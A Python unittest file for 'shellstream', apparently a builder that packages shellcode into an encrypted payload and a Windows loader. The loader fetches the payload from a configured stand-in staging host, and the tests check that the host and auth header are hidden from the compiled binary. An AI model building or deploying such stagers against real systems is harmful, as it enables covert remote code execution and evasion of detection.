import json
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "builder"))

from shellstream.builder import BuildError, build_loader, find_loader_dir
from shellstream.model import BuildConfig


HAS_MINGW = shutil.which("x86_64-w64-mingw32-g++") is not None


class BuilderTest(unittest.TestCase):
    def test_find_loader_dir(self):
        loader_dir = find_loader_dir()
        self.assertTrue((loader_dir / "src" / "main.cpp").is_file())
        self.assertTrue((loader_dir / "include" / "config.h").is_file())

    def test_rejects_empty_shellcode(self):
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(BuildError):
                build_loader(b"", BuildConfig(host="example.com"), tmp, no_compile=True)

    def test_no_compile_outputs(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "out"
            config = BuildConfig(
                host="example.com",
                port=9000,
                path="/x.bin",
                encryption="xor",
                method="thread",
            )
            result = build_loader(b"\x90\x90\xc3", config, out, no_compile=True)
            self.assertTrue((out / "payload.bin").is_file())
            self.assertTrue((out / "generated" / "config_generated.h").is_file())
            self.assertFalse((out / "loader.exe").exists())
            manifest = json.loads((out / "build.json").read_text())
            self.assertEqual(manifest["shellcode_size"], 3)
            self.assertIsNone(manifest["loader_sha256"])
            self.assertEqual(manifest["config"]["host"], "example.com")
            self.assertNotIn("key", manifest["config"])
            self.assertNotIn("compatible", result.logs[0])

    @unittest.skipUnless(HAS_MINGW, "MinGW-w64 compiler not installed")
    def test_full_mingw_build(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "dist"
            config = BuildConfig(
                host="unique-marker-host-98765.example",
                port=8443,
                path="/stage/payload.bin",
                https=True,
                header_name="X-Token",
                header_value="marker-secret-value",
                encryption="aes",
                method="thread",
                retry_delay_ms=1500,
                max_attempts=3,
            )
            shellcode = bytes(range(256)) * 4
            logs: list[str] = []
            result = build_loader(
                shellcode, config, out, log_callback=logs.append
            )
            loader_path = out / "loader.exe"
            payload_path = out / "payload.bin"
            self.assertTrue(loader_path.is_file())
            self.assertTrue(payload_path.is_file())
            self.assertEqual(loader_path.read_bytes()[:2], b"MZ")
            self.assertEqual(payload_path.read_bytes()[:4], b"SSP1")
            self.assertEqual(result.shellcode_size, len(shellcode))
            self.assertEqual(result.payload_size, payload_path.stat().st_size)
            self.assertTrue(any("Build complete" in line for line in result.logs))

            exe_bytes = loader_path.read_bytes()
            self.assertNotIn(b"unique-marker-host-98765.example", exe_bytes)
            self.assertNotIn(
                "unique-marker-host-98765.example".encode("utf-16-le"), exe_bytes
            )
            self.assertNotIn(b"marker-secret-value", exe_bytes)

            manifest = json.loads((out / "build.json").read_text())
            self.assertEqual(manifest["config"]["host"], "unique-marker-host-98765.example")
            self.assertEqual(manifest["config"]["encryption"], "aes")
            self.assertEqual(manifest["config"]["key_bytes"], 32)
            self.assertEqual(manifest["config"]["retry_delay_ms"], 1500)
            self.assertNotIn("marker-secret-value", json.dumps(manifest))
            self.assertEqual(
                manifest["payload_sha256"],
                __import__("hashlib").sha256(payload_path.read_bytes()).hexdigest(),
            )


if __name__ == "__main__":
    unittest.main()
